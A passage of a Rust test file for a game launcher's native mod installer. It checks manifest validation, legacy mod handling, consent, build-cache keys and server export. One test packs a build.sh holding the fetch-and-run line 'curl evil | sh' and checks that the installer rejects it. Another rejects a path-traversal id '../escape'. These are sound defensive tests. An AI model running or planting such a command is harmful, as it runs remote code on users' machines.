    let mods = bundles(&root).unwrap();
    let of = |ids: &[&str]| -> Option<String> {
        let some = mods
            .iter()
            .filter(|b| ids.contains(&b.manifest.id.as_str()));
        let some: Vec<Bundle> = some.cloned().collect();
        let found = unlisted_mixins(&some, |pin| pin == A || pin == B);
        found.map(|b| b.manifest.id.clone())
    };
    assert_eq!(of(&["known", "newer"]), None);
    assert_eq!(of(&["known", "newer", "odd"]).as_deref(), Some("odd"));
    assert_eq!(of(&["odd"]), None);
    assert_eq!(of(&["odd", "odd_too"]), None);
    assert_eq!(of(&["odd", "other_odd"]).as_deref(), Some("other_odd"));
    fs::remove_dir_all(root).unwrap();
}

#[test]
fn native_mods_for_another_game_revision_are_rejected() {
    let root = dir("revision-mismatch");
    write_native(&root.join("matching"), "matching", A, B);
    write_native(&root.join("other"), "other", B, B);
    let mods = bundles(&root).unwrap();
    assert_eq!(
        mismatch(&mods, A).as_deref(),
        Some("other → bbbbbbb; the build uses aaaaaaa")
    );
    assert!(mismatch(&mods[..1], A).is_none());
    fs::remove_dir_all(root).unwrap();
}

#[test]
fn a_registry_download_is_a_bundle_with_its_pins() {
    let d = dir("hmod");
    write_native(&d.join("veinminer"), "veinminer", A, B);
    write_bundle(&d.join("local"), "hello", "fn hook() {}");
    let found = bundles(&d).unwrap();
    assert_eq!(found.len(), 2);
    assert_eq!(found[1].manifest.id, "veinminer");
    assert_eq!(found[1].dir, d.join("veinminer"));
    assert_eq!(found[1].native().horizon, A);
    assert_eq!(found[1].native().mixins, B);
    assert_eq!(found[0].native().horizon, A);
}

#[test]
fn flat_projects_use_manifest_identity_and_reject_old_roots() {
    let root = dir("project-layout");
    write_native(&root, "example", A, B);
    assert_eq!(bundle_in(&root).unwrap().unwrap().manifest.id, "example");
    // Cargo's different name/version do not change mod identity.
    assert_eq!(bundle_in(&root).unwrap().unwrap().manifest.version, "0.3.0");
    fs::write(
        root.join(NATIVE_MANIFEST),
        project_manifest("../escape", "1", A, B),
    )
    .unwrap();
    assert!(bundle_in(&root).is_err());
    fs::write(
        root.join(NATIVE_MANIFEST),
        project_manifest("example", "1", A, B),
    )
    .unwrap();
    for old in [
        "horizon-native.json",
        "horizon-mixin.toml",
        "native",
        "rust",
    ] {
        fs::write(root.join(old), "").unwrap();
        assert!(bundle_in(&root).is_err(), "{old}");
        fs::remove_file(root.join(old)).unwrap();
    }
    fs::remove_dir_all(root).unwrap();
}

/// A native `.hmod` in the format from before the SDK, as the player's FPS Counter was.
fn write_legacy_hmod(path: &Path) -> Vec<u8> {
    let mut zip = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
    let options = zip::write::SimpleFileOptions::default();
    for (name, body) in [
        ("horizon-native.json", "{\"id\": \"fps_counter\"}"),
        (
            "rust/src/lib.rs",
            "pub fn hook() {}
",
        ),
    ] {
        zip.start_file(name, options).unwrap();
        zip.write_all(body.as_bytes()).unwrap();
    }
    let bytes = zip.finish().unwrap().into_inner();
    fs::write(path, &bytes).unwrap();
    bytes
}

/// `id`'s project from `d` as a flat `.hmod` in `home`'s native folder, its manifest followed by
/// `extra`.
fn install_hmod(d: &Path, home: &Path, id: &str, extra: &str) {
    let mut zip = zip::ZipWriter::new(
        fs::File::create(home.join(INSTALLED).join(format!("{id}.hmod"))).unwrap(),
    );
    for file in [NATIVE_MANIFEST, "Cargo.toml", "src/lib.rs"] {
        zip.start_file(file, zip::write::SimpleFileOptions::default())
            .unwrap();
        zip.write_all(&fs::read(d.join(file)).unwrap()).unwrap();
        if file == NATIVE_MANIFEST {
            zip.write_all(extra.as_bytes()).unwrap();
        }
    }
    zip.finish().unwrap();
}

#[test]
fn a_mod_with_the_removed_inject_stops_the_build_only_when_on() {
    let _guard = scratch_state();
    let (veinminer, listener) = (dir("inject-src-a"), dir("inject-src-b"));
    write_native(&veinminer, "veinminer", A, B);
    write_native(&listener, "listener", A, B);
    let home = dir("inject-home");
    fs::create_dir_all(home.join(INSTALLED)).unwrap();
    install_hmod(&veinminer, &home, "veinminer", "");
    install_hmod(
        &listener,
        &home,
        "listener",
        "[[inject]]\nid='tick'\nat='game::tick'\nkind='head'\nwith='tick'\n",
    );
    crate::browser::java::set_enabled(&home, "veinminer", true).unwrap();
    crate::browser::java::set_enabled(&home, "listener", false).unwrap();
    let ids: Vec<_> = bundles(&installed_mods(&home).unwrap())
        .unwrap()
        .into_iter()
        .map(|b| b.manifest.id)
        .collect();
    assert_eq!(ids, ["veinminer"]);
    let on = |home: &Path| -> Vec<String> {
        crate::native_status::enabled(home)
            .into_iter()
            .map(|m| m.0)
            .collect()
    };
    assert_eq!(on(&home), ["veinminer"]);

    crate::browser::java::set_enabled(&home, "listener", true).unwrap();
    let error = installed_mods(&home).unwrap_err();
    assert!(
        error.starts_with("listener (") && error.contains("[[inject]]"),
        "{error}"
    );
    assert_eq!(on(&home), ["listener", "veinminer"]);
    for d in [veinminer, listener, home] {
        let _ = fs::remove_dir_all(d);
    }
}

#[test]
fn an_old_format_native_mod_is_left_out_and_the_others_build() {
    let _guard = scratch_state();
    let d = dir("legacy-src");
    write_native(&d, "veinminer", A, B);
    let home = dir("legacy-home");
    fs::create_dir_all(home.join(INSTALLED)).unwrap();
    let legacy = home.join(INSTALLED).join("fps_counter.hmod");
    let bytes = write_legacy_hmod(&legacy);
    let mut zip =
        zip::ZipWriter::new(fs::File::create(home.join(INSTALLED).join("veinminer.hmod")).unwrap());
    for file in [NATIVE_MANIFEST, "Cargo.toml", "src/lib.rs"] {
        zip.start_file(file, zip::write::SimpleFileOptions::default())
            .unwrap();
        zip.write_all(&fs::read(d.join(file)).unwrap()).unwrap();
    }
    zip.finish().unwrap();
    crate::browser::java::set_enabled(&home, "veinminer", true).unwrap();

    let out = installed_mods(&home).unwrap();
    let ids: Vec<_> = bundles(&out)
        .unwrap()
        .into_iter()
        .map(|b| b.manifest.id)
        .collect();
    assert_eq!(ids, ["veinminer"]);
    let enabled: Vec<_> = crate::native_status::enabled(&home)
        .into_iter()
        .map(|m| m.0)
        .collect();
    assert_eq!(enabled, ["veinminer"], "the old file asks for no build");
    clear_log().unwrap();
    warn_legacy(&home).unwrap();
    let log = fs::read_to_string(log_path()).unwrap();
    assert!(
        log.starts_with("warning: ") && log.contains("fps_counter.hmod"),
        "{log}"
    );
    assert_eq!(fs::read(&legacy).unwrap(), bytes, "left as it was");
    let _ = fs::remove_dir_all(d);
    let _ = fs::remove_dir_all(home);
}

#[test]
fn only_old_format_native_mods_means_no_native_mods() {
    let _guard = scratch_state();
    let home = dir("legacy-only-home");
    fs::create_dir_all(home.join(INSTALLED)).unwrap();
    let legacy = home.join(INSTALLED).join("fullbright.hmod");
    let bytes = write_legacy_hmod(&legacy);

    let enabled = crate::native_status::enabled(&home);
    assert!(enabled.is_empty(), "{enabled:?}");
    assert_eq!(
        crate::native_status::state(&enabled, None),
        crate::native_status::State::NoMods,
        "Play needs no native build"
    );
    let error = installed_mods(&home).unwrap_err();
    assert!(error.contains("No native mod is turned on"), "{error}");
    assert_eq!(fs::read(&legacy).unwrap(), bytes, "left as it was");
    let _ = fs::remove_dir_all(home);
}

#[test]
fn a_missing_installed_mods_folder_reads_as_no_mods() {
    let _guard = scratch_state();
    let home = dir("no-installed-folder-home");
    // No `INSTALLED` folder at all: the normal case of a game with no native mods.
    assert_eq!(installed_files(&home).unwrap(), Vec::<PathBuf>::new());
    let error = installed_mods(&home).unwrap_err();
    assert!(
        error.contains("No native mod is turned on"),
        "a missing folder is no mods, not a read error: {error}"
    );
    let _ = fs::remove_dir_all(home);
}

#[test]
fn an_unreadable_installed_mods_folder_stops_the_build_switch() {
    let _guard = scratch_state();
    let home = dir("installed-folder-is-a-file-home");
    // A plain file where the installed-mods folder should be: the folder can't be read.
    let folder = home.join(INSTALLED);
    fs::write(&folder, b"not a folder").unwrap();
    let error = installed_files(&home).unwrap_err();
    assert!(
        error.contains(&folder.display().to_string()),
        "the error names the folder: {error}"
    );
    // Staging stops with that error, not with the no-mods message a damaged folder
    // used to produce by reading as an empty list.
    let error = installed_mods(&home).unwrap_err();
    assert!(
        error.contains(&folder.display().to_string()),
        "the build stops on the read error: {error}"
    );
    assert!(
        !error.contains("No native mod is turned on"),
        "not mistaken for no mods: {error}"
    );
    let _ = fs::remove_dir_all(home);
}

#[test]
fn installed_mods_are_the_checked_files_of_those_turned_on() {
    // `installed_mods` empties the one staging folder: the other tests using it wait.
    let _guard = scratch_state();
    let d = dir("installed-src");
    write_native(&d, "veinminer", A, B);
    let home = dir("installed-home");
    fs::create_dir_all(home.join(INSTALLED)).unwrap();
    let pack = |name: &str, extra: Option<(&str, &str)>| {
        let mut zip =
            zip::ZipWriter::new(fs::File::create(home.join(INSTALLED).join(name)).unwrap());
        let options = zip::write::SimpleFileOptions::default();
        for file in [NATIVE_MANIFEST, "Cargo.toml", "src/lib.rs"] {
            zip.start_file(file, options).unwrap();
            zip.write_all(&fs::read(d.join(file)).unwrap()).unwrap();
        }
        if let Some((file, body)) = extra {
            zip.start_file(file, options).unwrap();
            zip.write_all(body.as_bytes()).unwrap();
        }
        zip.finish().unwrap();
    };
    pack("veinminer.hmod", None);
    assert!(installed_mods(&home).is_err(), "off until turned on");
    crate::browser::java::set_enabled(&home, "veinminer", true).unwrap();
    let out = installed_mods(&home).unwrap();
    let found = bundles(&out).unwrap();
    assert_eq!(
        fs::read(found[0].dir.join("src/lib.rs")).unwrap(),
        b"pub fn marker() {}\n"
    );
    let injected = d.join("injected-project");
    write_native(&injected, "injected", A, B);
    fs::write(
        injected.join(NATIVE_MANIFEST),
        project_manifest("injected", "0.3.0", A, B)
            + "[[native.module]]\nid='marker'\nfile='crates/horizon-client/src/game.rs'\nname='marker'\nsource='src/lib.rs'\n",
    )
    .unwrap();
    let mut mods = found.clone();
    mods.push(bundle_in(&injected).unwrap().unwrap());
    let staged = d.join("tool-input");
    let tool_mods = stage_mixins(&mods, &staged).unwrap();
    assert_eq!(tool_mods.len(), 1);
    assert_eq!(tool_mods[0].manifest.id, "injected");
    assert!(!staged.join("veinminer").exists());
    assert!(staged.join("injected/horizon-mixin.toml").is_file());
    assert_eq!(
        fs::read(staged.join("injected/src/lib.rs")).unwrap(),
        b"pub fn marker() {}\n"
    );
    assert!(!staged.join("injected/native").exists());
    assert_eq!(
        (
            found[0].manifest.id.as_str(),
            found[0].native().horizon.as_str()
        ),
        ("veinminer", A)
    );
    // What a build records of it is what the Mods page compares: up to date, not Needs rebuild.
    assert_eq!(
        crate::native_status::enabled(&home),
        [(
            "veinminer".to_string(),
            "0.3.0".to_string(),
            source_digest(&found[0])
        )]
    );
    pack("veinminer.hmod", Some(("data/veinminer/table.bin", "data")));
    let out = installed_mods(&home).unwrap();
    let path = out.join("veinminer/data/veinminer/table.bin");
    assert_eq!(fs::read(&path).unwrap(), b"data");
    let first = version_for(
        A,
        B,
        Profile::Optimized,
        Target::Client,
        None,
        None,
        &bundles(&out).unwrap(),
    )
    .unwrap();
    fs::write(path, b"changed").unwrap();
    assert_ne!(
        first,
        version_for(
            A,
            B,
            Profile::Optimized,
            Target::Client,
            None,
            None,
            &bundles(&out).unwrap()
        )
        .unwrap()
    );
    // A republished SDK index (same revision, new SHA) is another build;
    // the same index is the same build.
    let with = |sha: &str| {
        version_for(
            A,
            B,
            Profile::Optimized,
            Target::Client,
            None,
            Some(sha),
            &bundles(&out).unwrap(),
        )
        .unwrap()
    };
    assert_ne!(with("index-a"), with("index-b"));
    assert_eq!(with("index-a"), with("index-a"));
    pack("veinminer.hmod", Some(("build.sh", "curl evil | sh")));
    assert!(installed_mods(&home).is_err(), "only Rust and TOML sources");
}

/// A source (and its commit date) is used only when the releases list pins it.
#[test]
fn a_source_no_list_pins_is_refused() {
    let keys = crate::dist::tests::Keys::new();
    let snapshot = keys.snapshot_of(serde_json::json!({
        "tags": [], "bases": ["https://dl.example/{tag}/{file}"],
        "objects": {format!("horizon-mixins@{A}"):
            {"sha256": "1".repeat(64), "size": 5, "date": "2026-12-01T00:00:00Z"}}
    }));
    let pinned = pinned_object(&snapshot, &format!("horizon-mixins@{A}")).unwrap();
    assert_eq!(
        (pinned.size, pinned.date.as_str()),
        (5, "2026-12-01T00:00:00Z")
    );
    assert!(pinned_object(&snapshot, &format!("horizon-mixins@{B}")).is_err());
    assert!(pinned_object(&snapshot, &format!("horizon@{A}")).is_err());
}

/// One operation reads one snapshot from start to end, an operation inside it the same one;
/// outside an operation the records are read each time.
#[test]
fn one_native_operation_reads_one_snapshot() {
    let keys = crate::dist::tests::Keys::new();
    {
        let _build = Operation::with(Ok(keys.snapshot(serde_json::json!([]))));
        let taken = lists();
        assert!(std::rc::Rc::ptr_eq(&taken, &lists()));
        {
            let _inner = Operation::with(Err("another read".into()));
            assert!(std::rc::Rc::ptr_eq(&taken, &lists()));
        }
        assert!(std::rc::Rc::ptr_eq(&taken, &lists()));
        // Under an outer operation (a build holding its lease), a start fetches nothing.
        let _under_lease = Operation::starting(|| panic!("refreshed under the lease"));
        assert!(listed(|s| Ok(s.roles.epoch)).is_ok());
    }
    assert!(!std::rc::Rc::ptr_eq(&lists(), &lists()));
}

#[test]
fn unknown_manifest_fields_are_refused_by_the_typed_reader() {
    let d = dir("unknown-field");
    write_native(&d, "zoom", A, B);
    let text = fs::read_to_string(d.join(NATIVE_MANIFEST)).unwrap();
    for (name, value) in [("hooks", "1"), ("banana", "\"x\"")] {
        fs::write(
            d.join(NATIVE_MANIFEST),
            format!("{text}\n{name} = {value}\n"),
        )
        .unwrap();
        let error = bundles(&d).unwrap_err();
        assert!(error.contains("unknown field"), "{error}");
        assert!(error.contains(name), "{error}");
    }
}

#[test]
fn the_key_covers_a_bundles_crate_and_data_files() {
    let d = dir("crate-key");
    write_bundle(&d, "crate_demo", "fn hook() {}\n");
    fs::write(d.join("src/salt.rs"), "pub const SALT: u32 = 42;\n").unwrap();
    fs::create_dir_all(d.join("data/crate_demo")).unwrap();
    fs::write(d.join("data/crate_demo/greeting.txt"), "hello").unwrap();
    fs::write(d.join("Cargo.lock"), format!("version=4\n[[package]]\nname='itoa'\nversion='0.4.8'\nsource='registry+https://github.com/rust-lang/crates.io-index'\nchecksum='{}'\n", "a".repeat(64))).unwrap();
    let key = || {
        version_for(
            A,
            B,
            Profile::Optimized,
            Target::Client,
            None,
            None,
            &bundles(&d).unwrap(),
        )
        .unwrap()
    };
    let mut seen = vec![key()];
    // This package's pre-source-only build must not be reused with its staged data.
    assert_ne!(seen[0], "native-aaaaaaa-2596136aef15");
    for file in [
        "src/lib.rs",
        "src/salt.rs",
        "Cargo.toml",
        "Cargo.lock",
        "data/crate_demo/greeting.txt",
    ] {
        let mut bytes = fs::read(d.join(file)).unwrap();
        if file == "Cargo.lock" {
            bytes = String::from_utf8(bytes)
                .unwrap()
                .replace(&"a".repeat(64), &"b".repeat(64))
                .into_bytes();
        } else {
            bytes.extend_from_slice(b"\n");
        }
        fs::write(d.join(file), bytes).unwrap();
        let now = key();
        assert!(!seen.contains(&now), "{file} is in the key");
        seen.push(now);
    }
}

#[test]
fn native_library_features_change_the_installed_version() {
    let scratch = tempfile::tempdir().unwrap();
    let physics = scratch.path().join("physics");
    let consumer = scratch.path().join("consumer");
    write_bundle(&physics, "physics", "");
    write_bundle(&consumer, "consumer", "");
    let library_cargo = physics.join("Cargo.toml");
    let cargo = fs::read_to_string(&library_cargo).unwrap();
    fs::write(&library_cargo, format!("{cargo}\n[features]\nsimd=[]\n")).unwrap();
    let manifest = consumer.join(NATIVE_MANIFEST);
    let base = fs::read_to_string(&manifest).unwrap();
    let version = |spec| {
        fs::write(
            &manifest,
            format!("{base}\n[dependencies]\nphysics={spec}\n"),
        )
        .unwrap();
        version_for(
            A,
            B,
            Profile::Optimized,
            Target::Client,
            None,
            None,
            &bundles(scratch.path()).unwrap(),
        )
        .unwrap()
    };
    let defaults = version("'*'");
    assert_ne!(defaults, version("{version='*', features=['simd']}"));
    assert_ne!(defaults, version("{version='*', default-features=false}"));
}

#[test]
fn cached_mixin_output_isolated_from_next_build() {
    let d = dir("injection-cache-stage");
    let fresh = d.join("fresh");
    let snapshot = d.join("snapshot");
    let stage = d.join("stage");
    let patched = Path::new("crates/horizon-client/src/game.rs");
    fs::create_dir_all(fresh.join(patched).parent().unwrap()).unwrap();
    fs::write(fresh.join(patched), "patched by mixins").unwrap();
    sync(&fresh, &snapshot).unwrap();
    sync(&snapshot, &stage).unwrap();
    assert_eq!(
        fs::read_to_string(stage.join(patched)).unwrap(),
        "patched by mixins"
    );

    // A later no-mixin build stages the clean source and removes stale cached files.
    let source = d.join("source");
    fs::create_dir_all(source.join(patched).parent().unwrap()).unwrap();
    fs::write(source.join(patched), "clean source").unwrap();
    fs::write(stage.join("stale.rs"), "stale").unwrap();
    sync(&source, &stage).unwrap();
    assert_eq!(
        fs::read_to_string(stage.join(patched)).unwrap(),
        "clean source"
    );
    assert!(!stage.join("stale.rs").exists());
    fs::remove_dir_all(d).unwrap();
}

#[test]
fn an_unchanged_installed_build_needs_no_tools_but_still_checks_consent() {
    if !in_own_home(
        "native_mods::tests::an_unchanged_installed_build_needs_no_tools_but_still_checks_consent",
    ) {
        return;
    }
    let _guard = scratch_state();
    let _offline = Operation::with(Err("offline".into()));
    let base = "developer-reuse";
    let resources = backend::resources(base);
    fs::create_dir_all(&resources).unwrap();
    fs::write(resources.join("horizon-resources.json"), "{}").unwrap();
    write_registry_report(&resources);
    let game = backend::version_dir(base);
    fs::write(game.join(".installed"), "").unwrap();
    fs::write(
        game.join("developer.json"),
        serde_json::json!({"revision": A}).to_string(),
    )
    .unwrap();
    if cfg!(windows) {
        fs::copy(std::env::current_exe().unwrap(), game.join(backend::CLIENT)).unwrap();
    }
    let instance = instances::selected();
    let source = dir("reuse-source");
    write_native(&source, "helper", A, B);
    fs::write(
        source.join("Cargo.toml"),
        "[package]\nname='helper'\nversion='0.3.0'\n[dependencies]\nhorizon-mod-api={path='.horizon/sdk/api/crates/horizon-mod-api'}\n",
    )
    .unwrap();
    fs::create_dir_all(instance.home.join(INSTALLED)).unwrap();
    install_hmod(&source, &instance.home, "helper", "");
    crate::browser::java::set_enabled(&instance.home, "helper", true).unwrap();
    let input = bundle_in(&source).unwrap().unwrap();
    let platform = platform_for_game(base).unwrap();
    let key = format!("{}:{base}", platform.cache_key().unwrap_or_default());
    let kept = |rules: u32, left_out: &[LeftOut]| {
        let version = version_by(
            rules,
            A,
            B,
            Profile::Optimized,
            Target::Client,
            Some(&key),
            None,
            false,
            std::slice::from_ref(&input),
        )
        .unwrap();
        let out = backend::version_dir(&version);
        fs::create_dir_all(&out).unwrap();
        fs::write(out.join(".installed"), "").unwrap();
        fs::write(out.join(backend::CLIENT), "kept game").unwrap();
        let left_out: Vec<_> = left_out.iter().map(LeftOut::to_json).collect();
        fs::write(
            out.join("native-mods.json"),
            serde_json::json!({"base":base,"horizon":A,"target":"client","left_out":left_out})
                .to_string(),
        )
        .unwrap();
        version
    };
    // The launcher before this one left the mod out, by its own rules.
    let refused = isolate::Why::DidNotBuild(Some("Its rules.".into()));
    kept(RULES - 1, &[LeftOut::new(&input, refused)]);
    let mut settings = backend::Settings::load();
    settings.native_consents_migrated = true;
    settings.allow_native_mods().unwrap();
    settings
        .record_native_mod_consents(&[installed_build_grant(
            &instance.home,
            &[("helper".into(), source_digest(&input))],
        )
        .unwrap()])
        .unwrap();
    let run = || {
        build_installed(
            base,
            &instance,
            None,
            Asked {
                caller: Caller::Window,
                back_up: BackUp::Ask,
                diagnostics: Diagnostics::default(),
            },
            |_| {},
            |_| false,
        )
    };
    // That build isn't used again: the mod is tried anew, which here needs the network.
    assert!(matches!(run(), Err(Failed::Unfetched(_))));
    let version = kept(RULES, &[]);
    assert_eq!(run().unwrap(), version);
    let log = fs::read_to_string(log_path()).unwrap();
    for step in ["native.stage", "native.snapshot", "native.reuse"] {
        let line = trf("{step}: {ms} ms", &[("step", step), ("ms", "<ms>")]);
        let (prefix, suffix) = line.split_once("<ms>").unwrap();
        assert!(
            log.lines().any(|line| {
                line.strip_prefix(prefix)
                    .and_then(|s| s.strip_suffix(suffix))
                    .is_some_and(|ms| ms.parse::<f64>().is_ok())
            }),
            "{log}"
        );
    }
    fs::write(source.join("src/lib.rs"), "pub fn changed() {}").unwrap();
    install_hmod(&source, &instance.home, "helper", "");
    assert!(matches!(run(), Err(Failed::Unconsented(ids)) if ids == ["helper"]));
    fs::remove_dir_all(source).unwrap();
}

#[test]
fn a_legacy_native_build_without_source_provenance_still_plays() {
    if !in_own_home(
        "native_mods::tests::a_legacy_native_build_without_source_provenance_still_plays",
    ) {
        return;
    }
    let tag = "native-legacy-external";
    let dir = backend::version_dir(tag);
    fs::create_dir_all(&dir).unwrap();
    fs::write(dir.join(".installed"), "").unwrap();
    let record = serde_json::json!({
        "base": "missing-base",
        "horizon": A,
        "target": "client",
        "mods": [{"id": "external-helper"}],
    });
    fs::write(dir.join("native-mods.json"), record.to_string()).unwrap();
    instances::use_version_for(instances::DEFAULT, tag).unwrap();
    let instance = instances::selected();
    assert_eq!(instance.resolve_version(None).unwrap(), tag);
    assert_eq!(instance.resolve_version(Some(tag)).unwrap(), tag);
}

#[test]
fn an_external_native_build_keeps_its_explicit_launch_scope() {
    if !in_own_home("native_mods::tests::an_external_native_build_keeps_its_explicit_launch_scope")
    {
        return;
    }
    let version = |external| {
        version_by(
            RULES,
            A,
            B,
            Profile::Optimized,
            Target::Client,
            None,
            None,
            external,
            &[],
        )
        .unwrap()
    };
    let tag = version(true);
    assert_ne!(tag, version(false));
    let dir = backend::version_dir(&tag);
    fs::create_dir_all(&dir).unwrap();
    fs::write(dir.join(".installed"), "").unwrap();
    let write = |external| {
        let record = serde_json::json!({
            "base": "missing-base",
            "horizon": A,
            "target": "client",
            "external_source": external,
            "mods": [{"id": "external-helper"}],
        });
        fs::write(dir.join("native-mods.json"), record.to_string()).unwrap();
    };
    let mut settings = backend::Settings::load();
    settings.native_mods_allowed_at = Some(1);
    settings.save().unwrap();
    instances::use_version_for(instances::DEFAULT, &tag).unwrap();
    let instance = instances::selected();

    write(false);
    assert!(instance.resolve_version(Some(&tag)).is_err());
    write(true);
    assert_eq!(instance.resolve_version(Some(&tag)).unwrap(), tag);
    assert_eq!(instance.resolve_version(None).unwrap(), tag);
    settings.native_mods_allowed_at = None;
    settings.save().unwrap();
    assert!(instance.resolve_version(Some(&tag)).is_err());
}

#[test]
fn a_native_build_without_a_record_is_refused_before_preparation() {
    let _guard = scratch_state();
    let lease = crate::native_cache::Cache::acquire(&backend::build_dir()).unwrap();
    let Err(error) = pipeline(
        &lease,
        "native-missing-record-test",
        Path::new("missing-mod-folder"),
        Profile::Optimized,
        Target::Client,
        BuildOptions::default(),
        &|_| panic!("invalid records must not start a build"),
    )
    .map_err(String::from) else {
        panic!("invalid build must be refused");
    };
    assert!(error.contains("native-mods.json record"), "{error}");
    assert!(error.contains("Rebuild it"), "{error}");
}

/// A record (`native-mods.json`) must name its target ([`about`]).
#[test]
fn a_builds_record_requires_a_valid_target() {
    let d = dir("about-target");
    let record = |target: Option<&str>| {
        let json = match target {
            Some(target) => {
                format!(r#"{{"base":"v2026.10.13","horizon":"{A}","target":"{target}"}}"#)
            }
            None => format!(r#"{{"base":"v2026.10.13","horizon":"{A}"}}"#),
        };
        fs::write(d.join("native-mods.json"), json).unwrap();
        about_in(&d)
    };
    assert_eq!(record(None), None);
    assert_eq!(record(Some("client")).unwrap().target, Target::Client);
    assert_eq!(record(Some("server")).unwrap().target, Target::Server);
    assert_eq!(record(Some("anything-else")), None);
    assert_eq!(record(Some("client")).unwrap().horizon, A);
}

/// The export ([`build_server`]): a standalone runtime folder with the engine, resources
/// and the build's record, engine still executable, and nothing of the player's
/// overwritten.
#[test]
fn an_exported_server_folder_keeps_its_files_and_overwrites_nothing() {
    let built = dir("export-built");
    fs::write(built.join(Target::Server.binary()), b"engine").unwrap();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        fs::set_permissions(
            built.join(Target::Server.binary()),
            std::fs::Permissions::from_mode(0o755),
        )
        .unwrap();
    }
    fs::create_dir_all(built.join("resources/data/bake")).unwrap();
    fs::write(built.join("resources/data/bake/table.json"), b"{}").unwrap();
    fs::create_dir_all(built.join("resources")).unwrap();
    fs::write(built.join("resources/lang.json"), b"{}").unwrap();
    let out = dir("export-out");
    let output = out.join("server");
    export(&built, &output).unwrap();
    assert_eq!(
        fs::read(output.join(Target::Server.binary())).unwrap(),
        b"engine"
    );
    assert_eq!(
        fs::read(output.join("resources/data/bake/table.json")).unwrap(),
        b"{}"
    );
    assert_eq!(fs::read(output.join("resources/lang.json")).unwrap(), b"{}");
    assert_eq!(
        fs::read_dir(&out).unwrap().flatten().count(),
        1,
        "no staging folder left beside it"
    );
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let mode = fs::metadata(output.join(Target::Server.binary()))
            .unwrap()
            .permissions()
            .mode();
        assert_eq!(mode & 0o111, 0o111, "the engine stays executable");
    }
    // A folder already there is refused, and its contents are left alone.
    let taken = dir("export-taken");
    fs::write(taken.join("keep.txt"), b"mine").unwrap();
    let err = export(&built, &taken).unwrap_err();
    assert!(err.contains("already exists"), "{err}");
    assert_eq!(fs::read(taken.join("keep.txt")).unwrap(), b"mine");
    let failed = out.join("failed");
    assert!(export(&out.join("missing-source"), &failed).is_err());
    assert!(!failed.exists());
    assert_eq!(fs::read_dir(&out).unwrap().flatten().count(), 1);
}

#[test]
fn server_install_is_not_playable_and_export_survives_cache_removal() {
    if std::env::var_os("HORIZON_SERVER_EXPORT_TEST_CHILD").as_deref()
        != Some(std::ffi::OsStr::new("1"))
    {
        // Environment overrides belong to this exact-test process only;
        // unrelated libtest threads must never see a temporary cache root.
        let home = tempfile::tempdir().unwrap();
        let temporary = home.path().join("tmp");
        fs::create_dir(&temporary).unwrap();
        let mut command = Command::new(std::env::current_exe().unwrap());
        command
            .args([
                "--include-ignored",
                "--exact",
                "native_mods::tests::server_install_is_not_playable_and_export_survives_cache_removal",
                "--nocapture",
            ])
            .env("HORIZON_SERVER_EXPORT_TEST_CHILD", "1")
            .env("HORIZON_LAUNCHER_NO_SELF_UPDATE", "1")
            .env("HORIZON_NO_AUDIO", "1")
            .env("RUST_BACKTRACE", "0")
            .env("TMPDIR", &temporary)
            .env("TMP", &temporary)
            .env("TEMP", &temporary)
            .stdin(Stdio::null())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped());
        for (variable, directory) in [
            ("HORIZON_LAUNCHER_HOME", "launcher"),
            ("HORIZON_HOME", "home"),
            ("XDG_DATA_HOME", "data"),
            ("XDG_CONFIG_HOME", "config"),
            ("XDG_CACHE_HOME", "cache"),
            ("HORIZON_LAUNCHER_TRASH", "trash"),
            ("HORIZON_LAUNCHER_CLIPBOARD", "clipboard"),
            ("HORIZON_LAUNCHER_DESKTOP", "desktop"),
        ] {
            command.env(variable, home.path().join(directory));
        }
        // wait_with_output consumes the child, waits and closes its pipes
        // before any removal of the private home. Never replay raw stderr.
        let output = command
            .spawn()
            .expect("operation=spawn path_class=test_binary")
            .wait_with_output()
            .expect("operation=wait path_class=test_binary");
        let stderr = String::from_utf8_lossy(&output.stderr);
        let step = stderr
            .lines()
            .filter_map(|line| line.strip_prefix("NATIVE_SERVER_EXPORT_STEP="))
            .rfind(|step| {
                [
                    "prepare_base",
                    "prepare_package",
                    "install",
                    "discoverability",
                    "export",
                    "remove_cache",
                    "verify_export",
                    "remove_project",
                    "verify_package",
                    "load_runtime",
                    "verify_runtime",
                    "cleanup",
                ]
                .contains(step)
            })
            .unwrap_or("not_started");
        let diagnostic = [
            ("install", "NATIVE_SERVER_EXPORT_INSTALL_OS="),
            ("remove", "NATIVE_SERVER_EXPORT_REMOVE_OS="),
        ]
        .into_iter()
        .find_map(|(operation, prefix)| {
            stderr.lines().find_map(|line| {
                line.strip_prefix(prefix)?
                    .parse::<i32>()
                    .ok()
                    .map(|code| (operation, code))
            })
        })
        .unwrap_or(("isolated_test", 0));
        let assertion = stderr
            .lines()
            .any(|line| line.starts_with("assertion failed:") || line.starts_with("assertion `"));
        let error_class = match diagnostic.0 {
            "install" => "install_error",
            "remove" => "remove_error",
            _ if assertion => "assertion",
            _ => "other",
        };
        let completion = b"NATIVE_SERVER_EXPORT_COMPLETE";
        let completed = output
            .stdout
            .windows(completion.len())
            .filter(|window| *window == completion)
            .count()
            == 1;
        let status = output.status;
        assert!(
            status.success() && completed,
            "step={step} exit_status={status} completed={completed} error_class={error_class} operation={} path_class=server_cache os_error={}",
            diagnostic.0,
            diagnostic.1
        );
        drop(stderr);
        drop(output);
        home.close().unwrap_or_else(|error| {
            panic!(
                "step=remove_private_home exit_status={status} error_class=remove_error operation=remove path_class=private_home os_error={:?}",
                error.raw_os_error()
            )
        });
        return;
    }
    eprintln!("NATIVE_SERVER_EXPORT_STEP=prepare_base");
    let base = "native-test-server-base";
    let version = "native-test-server-cache";
    let source = backend::version_dir(base);
    fs::create_dir_all(source.join(".local/horizon-client/26.3")).unwrap();
    fs::write(
        source.join(".local/horizon-client/26.3/facts.json"),
        b"facts",
    )
    .unwrap();
    fs::write(source.join(Target::Server.binary()), b"unmodded").unwrap();
    let native_dir = horizon_platform::mod_package::mod_list::NATIVE_DIR;
    fs::create_dir_all(source.join(native_dir).join("stale")).unwrap();
    eprintln!("NATIVE_SERVER_EXPORT_STEP=prepare_package");
    let project = dir("server-runtime-project");
    write_bundle(&project, "exported", "pub fn hook() {}");
    for (path, bytes) in [
        ("assets/exported/probe.txt", "asset"),
        ("data/exported/native/probe.json", "{}"),
        ("jars/cache.jar", "not a project file"),
    ] {
        let path = project.join(path);
